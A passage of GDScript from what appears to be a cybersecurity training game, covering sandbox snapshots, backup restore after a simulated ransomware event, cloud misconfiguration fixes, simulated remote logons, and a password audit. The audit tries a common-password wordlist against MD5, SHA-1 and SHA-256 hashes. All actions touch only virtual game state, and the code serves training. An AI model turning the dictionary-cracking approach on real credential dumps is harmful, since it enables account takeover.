		return {}
	if version < SAVE_VERSION:
		data = _migrate_save(data)
	return data

func create_sandbox_snapshot(label: String) -> String:
	if not is_sandbox():
		return ""
	_ensure_snapshot_dir()
	var now := int(Time.get_unix_time_from_system())
	var id := "snap_" + str(now)
	var suffix := 1
	while FileAccess.file_exists(SNAPSHOT_DIR + "/" + id + ".save"):
		id = "snap_" + str(now) + "_" + str(suffix)
		suffix += 1
	var data := _payload()
	data["snapshot_meta"] = {
		"id": id,
		"label": label.strip_edges() if label.strip_edges() != "" else "Snapshot " + sim_clock_text(),
		"created": sim_long_stamp(),
		"mode": game_mode,
	}
	var f := FileAccess.open(SNAPSHOT_DIR + "/" + id + ".save", FileAccess.WRITE)
	if f == null:
		return ""
	f.store_string(var_to_str(data))
	f.close()
	log_event("Application", 1704, "Information", machine_name, "A sandbox snapshot was created: " + String(data["snapshot_meta"]["label"]) + ".", false)
	return id

func restore_sandbox_snapshot(id: String) -> bool:
	if not is_sandbox() or id.strip_edges() == "":
		return false
	var data := _read_snapshot(SNAPSHOT_DIR + "/" + id.strip_edges() + ".save")
	if data.is_empty():
		return false
	_reset_session()
	var profile: Dictionary = data["profile"] if typeof(data.get("profile")) == TYPE_DICTIONARY else {}
	_apply_profile(profile)
	game_mode = "sandbox"
	_build_session_defaults()
	_apply_saved(data)
	session_ready = true
	_last_saved = ""
	user_role = career_title()
	_after_session()
	mode_changed.emit(game_mode)
	environment_reset.emit()
	push_notification("Sandbox restored", "The environment was restored from snapshot " + id + ".", "Sandbox")
	return true

func delete_sandbox_snapshot(id: String) -> bool:
	if id.strip_edges() == "":
		return false
	var path := SNAPSHOT_DIR + "/" + id.strip_edges() + ".save"
	if not FileAccess.file_exists(path):
		return false
	DirAccess.remove_absolute(path)
	return true

# Snapshots travel as plain files: an instructor can hand out a deliberately
# broken machine and the recipient imports it into their own sandbox.
const SNAPSHOT_EXPORT_DIR := "user://exports"

func export_sandbox_snapshot(id: String) -> String:
	if not is_sandbox():
		return ""
	var source := SNAPSHOT_DIR + "/" + id.strip_edges() + ".save"
	if not FileAccess.file_exists(source):
		return ""
	var data := _read_snapshot(source)
	if data.is_empty():
		return ""
	DirAccess.make_dir_recursive_absolute(SNAPSHOT_EXPORT_DIR)
	var meta: Dictionary = data.get("snapshot_meta", {}) if typeof(data.get("snapshot_meta")) == TYPE_DICTIONARY else {}
	var slug := String(meta.get("label", "snapshot")).to_lower()
	for ch in [" ", "/", "\\", ":", "*", "?", "\"", "<", ">", "|"]:
		slug = slug.replace(ch, "-")
	if slug.strip_edges() == "":
		slug = "snapshot"
	var target := SNAPSHOT_EXPORT_DIR + "/" + slug + ".save"
	var f := FileAccess.open(target, FileAccess.WRITE)
	if f == null:
		return ""
	f.store_string(var_to_str(data))
	f.close()
	return target

func import_sandbox_snapshot(source: String) -> String:
	if not is_sandbox() or source.strip_edges() == "":
		return ""
	var data := _read_snapshot(source)
	if data.is_empty():
		return ""
	_ensure_snapshot_dir()
	var now := int(Time.get_unix_time_from_system())
	var id := "snap_import_" + str(now)
	var suffix := 1
	while FileAccess.file_exists(SNAPSHOT_DIR + "/" + id + ".save"):
		id = "snap_import_" + str(now) + "_" + str(suffix)
		suffix += 1
	var meta: Dictionary = data.get("snapshot_meta", {}) if typeof(data.get("snapshot_meta")) == TYPE_DICTIONARY else {}
	var label := String(meta.get("label", "Imported snapshot"))
	if not label.ends_with("(imported)"):
		label += " (imported)"
	data["snapshot_meta"] = {
		"id": id,
		"label": label,
		"created": sim_long_stamp(),
		"mode": "sandbox",
	}
	var f := FileAccess.open(SNAPSHOT_DIR + "/" + id + ".save", FileAccess.WRITE)
	if f == null:
		return ""
	f.store_string(var_to_str(data))
	f.close()
	log_event("Application", 1704, "Information", machine_name, "A sandbox snapshot was imported: " + label + ".", false)
	return id

func reset_sandbox() -> void:
	if not is_sandbox():
		return
	start_session({"name": user_name, "role": profile_role, "mode": "sandbox"})
	environment_reset.emit()
	push_notification("Sandbox reset", "A clean environment is ready.", "Sandbox")

func sandbox_identity() -> Dictionary:
	return {"account": session_user(), "admin": is_admin_account(session_user()), "groups": groups_for_account(session_user())}

# --- Backup and recovery ------------------------------------------------
# A job is a schedule, a source and a target. A version is what a run wrote.
# Restore is a state change on the real file tree, so a restored share is
# readable in Explorer again instead of a button that says it is fixed.
const BACKUP_KINDS := ["Full", "Incremental"]
const ENCRYPTED_NOTE := "[encrypted] The file content was replaced by the ransomware payload. Restore it from a clean backup version."
var backup_jobs: Array = []
var encrypted_paths: Array = []
var ransomware_applied := false
var _backup_ready := false

func _build_backup() -> void:
	if _backup_ready:
		return
	_backup_ready = true
	for raw in (pack_value("backups", []) as Array):
		var job: Dictionary = (raw as Dictionary).duplicate(true)
		if not job.has("versions"):
			job["versions"] = []
		backup_jobs.append(job)
	if backup_jobs.is_empty():
		# Every pack keeps one working backup of its client folder, so the page
		# reads real state even when the pack does not tell a backup story.
		backup_jobs.append({
			"id": "bk-client",
			"name": "Client folder (nightly)",
			"kind": "Full",
			"source": client_folder(),
			"target": "vanta-backup-01:/srv/backup",
			"schedule": "Daily 02:00",
			"status": "Success",
			"last": "02:00",
			"rpo_minutes": 1440,
			"rto_minutes": 240,
			"offsite": false,
			"integrity": "Verified",
			"versions": [{"id": "v-1", "label": "02:00 · Full", "when": "02:00", "kind": "Full", "files": 0, "verified": true, "offsite": false}],
		})

func backup_rows() -> Array:
	_build_backup()
	return backup_jobs.duplicate(true)

func backup_job(id: String) -> Dictionary:
	_build_backup()
	for raw in backup_jobs:
		if String((raw as Dictionary).get("id", "")) == id:
			return raw
	return {}

func backup_versions(id: String) -> Array:
	var job := backup_job(id)
	return (job.get("versions", []) as Array).duplicate(true)

func _next_backup_version_id() -> String:
	var highest := 0
	for raw in backup_jobs:
		for entry in ((raw as Dictionary).get("versions", []) as Array):
			highest = maxi(highest, int(String((entry as Dictionary).get("id", "v-0")).trim_prefix("v-")))
	return "v-" + str(highest + 1)

func run_backup(id: String) -> String:
	var job := backup_job(id)
	if job.is_empty():
		return "No backup job with that id."
	var version_id := _next_backup_version_id()
	var files := 0
	var folder := resolve(String(job.get("source", "")))
	if not folder.is_empty() and folder["type"] == "folder":
		files = (folder["children"] as Dictionary).size()
	var kind := String(job.get("kind", "Full"))
	var version := {"id": version_id, "label": sim_clock_text() + " · " + kind, "when": sim_clock_text(), "kind": kind, "files": files, "verified": false, "offsite": false}
	# A full run replaces the chain; an incremental run adds to it.
	if kind == "Full":
		job["versions"] = [version]
	else:
		var versions: Array = job.get("versions", [])
		versions.append(version)
		job["versions"] = versions
	job["status"] = "Success"
	job["last"] = sim_clock_text()
	job["integrity"] = "Unchecked"
	log_event("Backup", 4001, "Information", machine_name, "Backup job " + String(job["name"]) + " wrote " + version_id + " (" + kind + ", " + str(files) + " items) to " + String(job["target"]) + ".")
	push_notification("Backup complete", String(job["name"]) + " · " + version_id, "Backup")
	return version_id

func verify_backup(id: String) -> String:
	var job := backup_job(id)
	if job.is_empty():
		return "No backup job with that id."
	var versions: Array = job.get("versions", [])
	if versions.is_empty():
		return "That job has no version to check."
	var newest: Dictionary = versions[versions.size() - 1]
	newest["verified"] = true
	job["integrity"] = "Verified"
	log_event("Backup", 4002, "Information", machine_name, "Integrity check passed for " + String(job["name"]) + " version " + String(newest["id"]) + ".")
	return "Version " + String(newest["id"]) + " verified: the checksum matches the manifest."

func send_backup_offsite(id: String) -> String:
	var job := backup_job(id)
	if job.is_empty():
		return "No backup job with that id."
	var versions: Array = job.get("versions", [])
	if versions.is_empty():
		return "That job has no version to copy."
	var newest: Dictionary = versions[versions.size() - 1]
	newest["offsite"] = true
	job["offsite"] = true
	log_event("Backup", 4003, "Information", machine_name, "Version " + String(newest["id"]) + " of " + String(job["name"]) + " was copied off site.")
	return "Version " + String(newest["id"]) + " copied to the off-site vault."

func backup_summary() -> Dictionary:
	_build_backup()
	var versions := 0
	var verified := 0
	var offsite := 0
	var last := ""
	var rpo := 0
	var rto := 0
	for raw in backup_jobs:
		var job: Dictionary = raw
		rpo = maxi(rpo, int(job.get("rpo_minutes", 0)))
		rto = maxi(rto, int(job.get("rto_minutes", 0)))
		if String(job.get("last", "")) > last:
			last = String(job["last"])
		for entry in (job.get("versions", []) as Array):
			var version: Dictionary = entry
			versions += 1
			if bool(version.get("verified", false)):
				verified += 1
			if bool(version.get("offsite", false)):
				offsite += 1
	return {
		"jobs": backup_jobs.size(),
		"versions": versions,
		"verified": verified,
		"offsite": offsite,
		"last": last,
		"rpo_minutes": rpo,
		"rto_minutes": rto,
		"encrypted": encrypted_paths.size(),
		"status": "At risk" if encrypted_paths.size() > 0 else ("Healthy" if backup_jobs.size() > 0 else "No job"),
	}

func ransomware_paths() -> Array:
	return (pack_value("ransomware", {}) as Dictionary).get("paths", [])

# The pack says which files the payload reached. Applying it here means the
# read path, Explorer and the restore action all see the same tree.
func _apply_ransomware() -> void:
	if ransomware_applied:
		return
	var plan: Dictionary = pack_value("ransomware", {})
	if plan.is_empty():
		return
	ransomware_applied = true
	_build_backup()
	var originals: Dictionary = {}
	for raw_path in (plan.get("paths", []) as Array):
		var path := String(raw_path)
		var node := resolve(path)
		if node.is_empty() or node["type"] != "file":
			continue
		originals[path] = String(node["content"])
		node["content"] = ENCRYPTED_NOTE
		if not encrypted_paths.has(path):
			encrypted_paths.append(path)
	if originals.is_empty():
		return
	# The clean copy rides in the oldest version, which is what the story says
	# the night shift left behind.
	var placed := false
	for raw in backup_jobs:
		var job: Dictionary = raw
		var versions: Array = job.get("versions", [])
		if placed or versions.is_empty():
			continue
		var version: Dictionary = versions[0]
		version["paths"] = originals.duplicate(true)
		version["files"] = originals.size()
		placed = true

func restore_backup(version_id: String) -> String:
	for raw in backup_jobs:
		var job: Dictionary = raw
		for entry in (job.get("versions", []) as Array):
			var version: Dictionary = entry
			if String(version.get("id", "")) != version_id:
				continue
			var paths: Dictionary = version.get("paths", {})
			if paths.is_empty():
				return "Version " + version_id + " carries no file data to restore. Choose the 02:00 full copy."
			var restored := 0
			for raw_path in paths.keys():
				var path := String(raw_path)
				var node := resolve(path)
				if node.is_empty() or node["type"] != "file":
					continue
				node["content"] = String(paths[raw_path])
				encrypted_paths.erase(path)
				restored += 1
			if restored == 0:
				return "The files in " + version_id + " no longer exist on this machine."
			log_event("Backup", 4100, "Warning", machine_name, "Restored " + str(restored) + " file(s) from backup version " + version_id + " into " + String(job["name"]) + ".")
			push_notification("Restore complete", str(restored) + " file(s) restored from " + version_id + ".", "Backup")
			_incident_step("restore")
			files_changed.emit("/")
			return "Restored " + str(restored) + " file(s) from " + version_id + ". The share is readable again."
	return "No backup version with that id."

# --- Cloud console -------------------------------------------------------
# One pack may describe a cloud account. The console reads and fixes that
# state; a fix is saved, so a reloaded session keeps the closed bucket.
const CLOUD_PROVIDERS := ["Vanta Cloud", "AWS", "Azure", "GCP"]
var cloud: Dictionary = {}
var cloud_fixes: Dictionary = {}
var _cloud_ready := false

func _build_cloud() -> void:
	if _cloud_ready:
		return
	_cloud_ready = true
	var data = pack_value("cloud", {})
	if typeof(data) == TYPE_DICTIONARY:
		cloud = (data as Dictionary).duplicate(true)

func has_cloud_account() -> bool:
	_build_cloud()
	return not cloud.is_empty()

func cloud_assets() -> Dictionary:
	_build_cloud()
	return cloud

func cloud_audit_rows(limit: int = 20) -> Array:
	_build_cloud()
	var rows: Array = cloud.get("audit", [])
	return rows.slice(0, mini(limit, rows.size()))

# A finding is derived from the assets and the fixes, so a closed bucket stops
# being a finding without a second list to keep true.
func cloud_findings() -> Array:
	_build_cloud()
	var out: Array = []
	for raw in (cloud.get("buckets", []) as Array):
		var bucket: Dictionary = raw
		if bool(bucket.get("public", false)) and not cloud_fixes.has("bucket:" + String(bucket.get("name", ""))):
			out.append({"key": "bucket:" + String(bucket["name"]), "kind": "bucket", "id": String(bucket["name"]), "severity": "Critical", "title": "Public bucket " + String(bucket["name"]), "detail": "The bucket allows anonymous reads, so every object in it is public."})
	for raw in (cloud.get("keys", []) as Array):
		var key: Dictionary = raw
		var key_name := String(key.get("name", ""))
		if cloud_fixes.has("key:" + key_name):
			continue
		if String(key.get("scope", "")) == "*" or int(key.get("age_days", 0)) > 90:
			out.append({"key": "key:" + key_name, "kind": "key", "id": key_name, "severity": "High", "title": "Broad API key " + key_name, "detail": "Scope " + String(key.get("scope", "*")) + ", " + str(int(key.get("age_days", 0))) + " days old, no expiry."})
	for raw in (cloud.get("users", []) as Array):
		var user: Dictionary = raw
		var user_name := String(user.get("name", ""))
		if cloud_fixes.has("user:" + user_name):
			continue
		if bool(user.get("admin", false)) and not bool(user.get("mfa", false)):
			out.append({"key": "user:" + user_name, "kind": "user", "id": user_name, "severity": "High", "title": "Admin without MFA " + user_name, "detail": "The account can manage the whole subscription and signs in with a password only."})
	for raw in (cloud.get("vms", []) as Array):
		var vm: Dictionary = raw
		var vm_name := String(vm.get("name", ""))
		if cloud_fixes.has("vm:" + vm_name):
			continue
		if String(vm.get("public_ip", "")) != "" and bool(vm.get("staging", false)):
			out.append({"key": "vm:" + vm_name, "kind": "vm", "id": vm_name, "severity": "Medium", "title": "Staging VM with a public address " + vm_name, "detail": "A staging host answers on " + String(vm["public_ip"]) + ". Staging should not be reachable from the internet."})
	return out

func cloud_fix(kind: String, id: String) -> String:
	_build_cloud()
	if cloud.is_empty():
		return "This engagement has no cloud account."
	match kind:
		"bucket":
			for raw in (cloud.get("buckets", []) as Array):
				var bucket: Dictionary = raw
				if String(bucket.get("name", "")) == id:
					bucket["public"] = false
					cloud_fixes["bucket:" + id] = true
					return _cloud_after_fix("bucket", id, "Public read access removed from " + id + ".")
		"key":
			for raw in (cloud.get("keys", []) as Array):
				var key: Dictionary = raw
				if String(key.get("name", "")) == id:
					key["scope"] = "read:staging"
					key["age_days"] = 0
					cloud_fixes["key:" + id] = true
					return _cloud_after_fix("key", id, "Key " + id + " rotated and scoped to read:staging.")
		"user":
			for raw in (cloud.get("users", []) as Array):
				var user: Dictionary = raw
				if String(user.get("name", "")) == id:
					user["mfa"] = true
					cloud_fixes["user:" + id] = true
					return _cloud_after_fix("user", id, "MFA required for " + id + ".")
		"vm":
			for raw in (cloud.get("vms", []) as Array):
				var vm: Dictionary = raw
				if String(vm.get("name", "")) == id:
					vm["public_ip"] = ""
					cloud_fixes["vm:" + id] = true
					return _cloud_after_fix("vm", id, "Public address removed from " + id + ".")
	return "No cloud asset with that id."

func _cloud_after_fix(kind: String, id: String, message: String) -> String:
	var entry := {"time": sim_clock_text(), "actor": session_user(), "action": "Fixed " + kind + ":" + id}
	var audit: Array = cloud.get("audit", [])
	audit.push_front(entry)
	cloud["audit"] = audit
	log_event("Cloud", 9003, "Information", machine_name, "Cloud console: " + message)
	push_notification("Cloud fix", message, "Cloud Console")
	return message

# --- Session, persistence and display -----------------------------------

const SAVE_FILE := "session.save"
# Saves move forward, never sideways: a file written by an older build is
# upgraded key by key, and only a file from a newer build is refused.
const SAVE_VERSION := 13
const SAVE_MIN_VERSION := 3
const MIN_BRIGHTNESS := 15
const SHIFT_START_MIN := 9 * 60
const SHIFT_LENGTH_MIN := 8 * 60
const SHIFT_SECONDS_PER_MINUTE := 3.0
const SHIFT_WARN_MIN := 60
const SIM_YEAR := 2026
const SIM_MONTH := 12
const SIM_DAY := 8
const SCALES := ["100%", "125%", "150%"]

func sim_datetime() -> Dictionary:
	var total := SHIFT_START_MIN + int(shift_minutes)
	var day_offset := (shift_day - 1) + total / 1440
	var minute_of_day := total % 1440
	var base := Time.get_unix_time_from_datetime_dict({"year": SIM_YEAR, "month": SIM_MONTH, "day": SIM_DAY, "hour": 0, "minute": 0, "second": 0})
	return Time.get_datetime_dict_from_unix_time(int(base) + day_offset * 86400 + minute_of_day * 60)

func sim_clock_text() -> String:
	var t := sim_datetime()
	return "%02d:%02d" % [int(t["hour"]), int(t["minute"])]

func sim_date_text() -> String:
	var t := sim_datetime()
	return "%d/%d/%d" % [int(t["month"]), int(t["day"]), int(t["year"])]

func sim_long_stamp() -> String:
	var t := sim_datetime()
	return "%04d-%02d-%02d %02d:%02d" % [int(t["year"]), int(t["month"]), int(t["day"]), int(t["hour"]), int(t["minute"])]

func sim_seconds_text() -> String:
	var t := sim_datetime()
	return "%02d:%02d:%02d" % [int(t["hour"]), int(t["minute"]), int(t["second"])]
const ROLES := {
	"Penetration Tester": "pentest",
	"SOC Analyst": "blue",
	"Red Team Operator": "redteam",
	"Threat Hunter": "threat",
}

var session_ready := false
var profile_role := "Penetration Tester"
var shift_day := 1
var shift_minutes := 0.0
var _shift_accum := 0.0
var _shift_warned := false
var _last_saved := ""
# Session provenance: shown on the menu when a save cannot be opened, and by
# the "welcome back" card when it can.
var save_issue := ""
var save_upgraded_from := 0
var resumed := false
var sound_enabled := true
var reduce_motion := false
var high_contrast := false
var onboarding: Dictionary = {}
var engagement_id := ""
var engagement_seed := 0

# The pack's scenario file, read once per engagement. The machine, its lessons
# and the evidence rules are shared; probes, case indicators, the client
# folder and the campaign timeline belong to the pack.
var _pack_data: Dictionary = {}
var _pack_data_id := ""

func pack_data() -> Dictionary:
	if _pack_data_id != engagement_id:
		_pack_data = EngagementCatalog.scenario(engagement_id)
		_pack_data_id = engagement_id
	return _pack_data

func pack_value(key: String, fallback: Variant) -> Variant:
	var data := pack_data()
	return data[key] if data.has(key) else fallback

# Where the client's shared folder lives. A pack may move it, so the report,
# the archive and the file tree all read this instead of a literal path.
func client_folder() -> String:
	return String(EngagementCatalog.raw_value(engagement_id, "client_folder", "/Documents/Clients/ACME"))

func client_folder_name() -> String:
	return client_folder().get_file()

func remote_session(ip: String) -> Dictionary:
	var host := host_by_ip(ip)
	if host.is_empty():
		return {}
	var key := String(host["ip"])
	if not remote_state.has(key):
		remote_state[key] = _build_remote_host(host)
	var session: Dictionary = remote_state[key]
	# Saves written before remote desktops existed get their accounts and log
	# from the host definition, so the machine is still signable.
	if not session.has("accounts"):
		var fresh := _build_remote_host(host)
		for field in ["accounts", "log", "wallpaper"]:
			if not session.has(field):
				session[field] = fresh[field]
	return session

func remote_root(ip: String) -> Dictionary:
	var session := remote_session(ip)
	if session.is_empty():
		return {}
	return session["root"]

func remote_resolve(ip: String, path: String) -> Dictionary:
	var root := remote_root(ip)
	if root.is_empty():
		return {}
	if path == "" or path == "/":
		return root
	var node: Dictionary = root
	for part in path.trim_prefix("/").split("/", false):
		if node["type"] != "folder":
			return {}
		var kids: Dictionary = node["children"]
		var key := String(part).to_lower()
		if not kids.has(key):
			return {}
		node = kids[key]
	return node

func remote_children_of(ip: String, path: String) -> Array:
	var node := remote_resolve(ip, path)
	if node.is_empty() or node["type"] != "folder":
		return []
	var kids: Dictionary = node["children"]
	var out: Array = kids.values()
	out.sort_custom(_sort_items)
	return out

func remote_read_file(ip: String, path: String) -> String:
	var node := remote_resolve(ip, path)
	if node.is_empty() or node["type"] != "file":
		return ""
	return String(node["content"])

func remote_write_file(ip: String, path: String, content: String) -> bool:
	var name := path.get_file()
	var parent := remote_resolve(ip, parent_path(path))
	if name == "" or parent.is_empty() or parent["type"] != "folder":
		return false
	var existing := _remote_child(parent, name)
	if not existing.is_empty():
		if existing["type"] != "file":
			return false
		existing["content"] = content
		check_remote_remediation(ip, path, content)
		return true
	_add_file(parent, name, content)
	check_remote_remediation(ip, path, content)
	return true

# Remote remediation needs the same verbs as the local shell: a player who can
# only read over SSH cannot patch a config or remove a persistence task.
func remote_make_folder(ip: String, path: String) -> bool:
	var clean := path.trim_suffix("/")
	var name := clean.get_file()
	var parent := remote_resolve(ip, parent_path(clean))
	if name == "" or parent.is_empty() or parent["type"] != "folder":
		return false
	if not _remote_child(parent, name).is_empty():
		return false
	_add_folder(parent, name)
	remote_log(ip, "Created directory " + clean + ".")
	return true

func remote_delete(ip: String, path: String) -> String:
	var clean := path.trim_suffix("/")
	if clean == "" or clean == "/":
		return "rm: refusing to remove the remote root."
	var node := remote_resolve(ip, clean)
	if node.is_empty():
		return "rm: cannot remove '%s': No such file or directory" % clean
	var parent := remote_resolve(ip, parent_path(clean))
	if parent.is_empty() or parent["type"] != "folder":
		return "rm: cannot remove '%s': Permission denied" % clean
	(parent["children"] as Dictionary).erase(String(node["name"]).to_lower())
	remote_log(ip, "Deleted " + clean + ".")
	return ""

func remote_move(ip: String, from: String, to: String) -> String:
	var node := remote_resolve(ip, from)
	if node.is_empty():
		return "mv: cannot stat '%s': No such file or directory" % from
	var target := to.trim_suffix("/")
	var dest := remote_resolve(ip, target)
	if not dest.is_empty() and dest["type"] == "folder":
		target += "/" + String(node["name"])
		dest = remote_resolve(ip, target)
	if not dest.is_empty():
		return "mv: cannot move to '%s': File exists" % target
	var parent := remote_resolve(ip, parent_path(target))
	if parent.is_empty() or parent["type"] != "folder":
		return "mv: cannot move to '%s': Not a directory" % target
	var old_parent := remote_resolve(ip, parent_path(from))
	if not old_parent.is_empty():
		(old_parent["children"] as Dictionary).erase(String(node["name"]).to_lower())
	_remote_attach(parent, node, target.get_file())
	remote_log(ip, "Moved " + from + " to " + target + ".")
	return ""

func remote_copy(ip: String, from: String, to: String) -> String:
	var node := remote_resolve(ip, from)
	if node.is_empty() or node["type"] != "file":
		return "cp: cannot stat '%s': No such file or directory" % from
	var target := to.trim_suffix("/")
	var dest := remote_resolve(ip, target)
	if not dest.is_empty() and dest["type"] == "folder":
		target += "/" + String(node["name"])
	var parent := remote_resolve(ip, parent_path(target))
	if parent.is_empty() or parent["type"] != "folder":
		return "cp: cannot create '%s': Not a directory" % target
	if not _remote_child(parent, target.get_file()).is_empty():
		return "cp: cannot create '%s': File exists" % target
	_remote_attach(parent, node, target.get_file())
	remote_log(ip, "Copied " + from + " to " + target + ".")
	return ""

# A moved node keeps its subtree, but every path below it has to be rebuilt
# from the new parent or `ls` would print the old location.
func _remote_attach(parent: Dictionary, node: Dictionary, name: String) -> Dictionary:
	var copy := node.duplicate(true)
	copy["name"] = name
	copy["path"] = _child_path(parent, name)
	var kids: Dictionary = {}
	for key in (copy["children"] as Dictionary).keys():
		var child: Dictionary = (copy["children"] as Dictionary)[key]
		kids[key] = _remote_attach(copy, child, String(child["name"]))
	copy["children"] = kids
	(parent["children"] as Dictionary)[name.to_lower()] = copy
	return copy

# --- Remote accounts and desktops ----------------------------------------
# A remote machine has its own accounts and its own log. Changing a password
# there changes nothing on this workstation.
const REMOTE_PASSWORD := "remote#2026"

func remote_accounts(ip: String) -> Array:
	var session := remote_session(ip)
	if session.is_empty():
		return []
	var out: Array = session.get("accounts", [])
	return out

func remote_account(ip: String, account_name: String) -> Dictionary:
	for raw in remote_accounts(ip):
		var account: Dictionary = raw
		if String(account.get("name", "")).to_lower() == account_name.strip_edges().to_lower():
			return account
	return {}

func remote_log(ip: String, message: String) -> void:
	var session := remote_session(ip)
	if session.is_empty():
		return
	var lines: Array = session.get("log", [])
	lines.push_front(sim_clock_text() + "  " + message)
	while lines.size() > 60:
		lines.pop_back()
	session["log"] = lines

func remote_log_lines(ip: String) -> Array:
	var session := remote_session(ip)
	return session.get("log", [])

func remote_set_password(ip: String, account_name: String, password: String) -> String:
	var account := remote_account(ip, account_name)
	if account.is_empty():
		return "No such account on " + ip + "."
	if password.length() < 8:
		return "The password must be at least 8 characters."
	account["password"] = password
	var host := machine_state(ip)
	remote_log(ip, "Password reset for local account " + String(account["name"]) + ".")
	log_event("Security", 4724, "Warning", String(host.get("hostname", ip)), "An attempt was made to reset the password of " + String(account["name"]) + " on the remote machine.", true)
	return ""

func remote_set_account_enabled(ip: String, account_name: String, enabled: bool) -> String:
	var account := remote_account(ip, account_name)
	if account.is_empty():
		return "No such account on " + ip + "."
	account["enabled"] = enabled
	var host := machine_state(ip)
	remote_log(ip, "Local account " + String(account["name"]) + (" enabled." if enabled else " disabled."))
	log_event("Security", 4722 if enabled else 4725, "Information", String(host.get("hostname", ip)), "A remote local account was " + ("enabled" if enabled else "disabled") + ": " + String(account["name"]) + ".", true)
	return ""

func remote_attempt_logon(ip: String, account_name: String, password: String) -> Dictionary:
	var state := machine_state(ip)
	if state.is_empty():
		return {"ok": false, "reason": "That address is not in the asset list."}
	if not bool(state.get("online", false)):
		return {"ok": false, "reason": "The machine is powered off."}
	if String(state.get("protocol", "")) == "":
		return {"ok": false, "reason": "No remote shell is exposed on this host."}
	var account := remote_account(ip, account_name)
	if account.is_empty():
		return {"ok": false, "reason": "The user name or password is incorrect."}
	if not bool(account.get("enabled", true)):
		return {"ok": false, "reason": "The remote account is disabled."}
	if String(account.get("password", REMOTE_PASSWORD)) != password:
		remote_log(ip, "Failed logon for " + String(account["name"]) + " over " + String(state["protocol"]) + ".")
		log_event("Security", 4625, "Warning", String(state["hostname"]), "An account failed to log on over " + String(state["protocol"]) + ". Account: " + String(account["name"]) + ".", true)
		return {"ok": false, "reason": "The user name or password is incorrect."}
	if remote_session_for(ip) < 0:
		remote_sessions.append({"ip": ip, "protocol": String(state["protocol"]), "user": String(account["name"]), "since": sim_clock_text()})
	else:
		var at := remote_session_for(ip)
		var known: Dictionary = remote_sessions[at]
		known["user"] = String(account["name"])
	remote_log(ip, "Successful logon for " + String(account["name"]) + " over " + String(state["protocol"]) + ".")
	log_event("Security", 4624, "Information", String(state["hostname"]), "An account was successfully logged on over " + String(state["protocol"]) + ". Account: " + String(account["name"]) + ". Source: " + local_ip + ".", true)
	machines_changed.emit()
	return {"ok": true, "reason": "Signed in to " + String(state["hostname"]) + " as " + String(account["name"]) + ".", "protocol": String(state["protocol"])}

func remote_desktop_state(ip: String) -> Dictionary:
	var state := machine_state(ip)
	if state.is_empty():
		return {}
	var session := remote_session(ip)
	var seed := _host_seed(ip)
	var hue := float(seed % 360) / 360.0
	return {
		"ip": ip,
		"hostname": String(state["hostname"]),
		"role": String(state["role"]),
		"os": String(state["os"]),
		"online": bool(state["online"]),
		"protocol": String(state["protocol"]),
		"user": String(session.get("user", state["user"])),
		"uptime": String(state["uptime"]),
		"connected": remote_session_for(ip) >= 0,
		"accounts": remote_accounts(ip),
		"wallpaper": Color.from_hsv(hue, 0.42, 0.28),
		"accent": Color.from_hsv(hue, 0.55, 0.95),
		"cwd": String(session.get("cwd", "/")),
		"log": remote_log_lines(ip),
	}

# A remote desktop differs by operating system: a Windows server shows its
# role and services, a Linux host shows units and the sensor log. The panel is
# built from the host definition, so it cannot drift from the machine.
func remote_system_summary(ip: String) -> Dictionary:
	var host := host_by_ip(ip)
	if host.is_empty():
		return {}
	var os_text := String(host["os"])
	var lower := os_text.to_lower()
	var linux := lower.contains("ubuntu") or lower.contains("linux") or lower.contains("debian")
	var rows: Array = []
	if linux:
		rows.append("kernel  6.8.0-45-generic")
		rows.append("init    systemd · target multi-user")
		for p in host["ports"]:
			if String(p["state"]) != "open":
				continue
			rows.append("unit    %s.service · %s" % [_remote_daemon(String(p["service"])), String(p["version"])])
		rows.append("syslog  /var/log/soc-sensor.log")
	else:
		rows.append("Server Manager · Local Server")
		rows.append("product  " + os_text)
		rows.append("domain   " + domain)
		for p in host["ports"]:
			if String(p["state"]) != "open":
				continue
			rows.append("service  %s · %s" % [_remote_daemon(String(p["service"])), String(p["version"])])
		rows.append("event log  Windows Logs · System")
	return {"title": "SYSTEM · " + ("LINUX" if linux else "WINDOWS SERVER"), "rows": rows}

func _remote_daemon(service_name: String) -> String:
	match service_name:
		"ssh":
			return "sshd"
		"http", "https", "http-alt", "https-alt":
			return "nginx"
		"mysql":
			return "mysqld"
		"ftp":
			return "ftpd"
		"smb":
			return "smbd"
		"rdp":
			return "TermService"
	return service_name

# --- Password audit ------------------------------------------------------
# A dump of hashes is a puzzle, not decoration: the auditor tries a short
# wordlist against MD5, SHA-1 and SHA-256 digests and names the account that
# reused a weak secret.
const CRACK_WORDS := [
	"changeme", "admin", "password", "welcome", "letmein", "qwerty",
	"Summer2026", "Company123", "P@ssw0rd", "backup", "service", "root",
	"Winter-Sunrise-42", "Hale2026!", "Vanta#2026", "Svc!Backup2026",
]

func crack_digest(digest: String) -> String:
	var needle := digest.strip_edges().to_lower()
	if needle == "":
		return ""
	for raw in CRACK_WORDS:
		var word := String(raw)
		if needle.length() == 32 and word.md5_text() == needle:
			return word
		if needle.length() == 40 and word.sha1_text() == needle:
			return word
		if needle.length() == 64 and word.sha256_text() == needle:
			return word
	return ""

func _build_remote_host(host: Dictionary) -> Dictionary:
	var root := {"name": "/", "type": "folder", "path": "/", "children": {}, "content": ""}
	var users: Array = host["users"]
	var owner := "user"
	if not users.is_empty():
		owner = String(users[0])
	var etc := _remote_folder(root, "etc")
	var passwd := "root:x:0:0:root:/root:/bin/bash\n"
	for u in users:
		passwd += "%s:x:1000:1000:%s:/home/%s:/bin/bash\n" % [String(u), String(u), String(u)]
	_remote_file(etc, "passwd", passwd)
	_remote_file(etc, "hostname", String(host["hostname"]) + "\n")
	_remote_file(etc, "os-release", "NAME=\"%s\"\nPRETTY_NAME=\"%s\"\n" % [String(host["os"]), String(host["os"])])
	var home := _remote_folder(root, "home")
	_remote_folder(home, owner)
	_remote_folder(root, "tmp")
	_remote_folder(root, "srv")
	_remote_folder(root, "opt")
	var log := _remote_folder(_remote_folder(root, "var"), "log")
	var lines: Array = []
	for a in alerts:
		if String(a["destination"]) == String(host["ip"]) or String(a["source"]) == String(host["ip"]):
			lines.append("%s  %s  %s -> %s  [%s]" % [String(a["time"]), String(a["severity"]).to_upper(), String(a["source"]), String(a["destination"]), String(a["status"])])
	if lines.is_empty():
		lines.append("No sensor alerts recorded for this host in the current window.")
	var log_text := "# SOC sensor log for " + String(host["hostname"]) + " (" + String(host["ip"]) + ")\n"
	log_text += "\n".join(PackedStringArray(lines)) + "\n"
	_remote_file(log, "soc-sensor.log", log_text)
	# The Linux depth lives in the files a real host keeps: shadow hashes, the
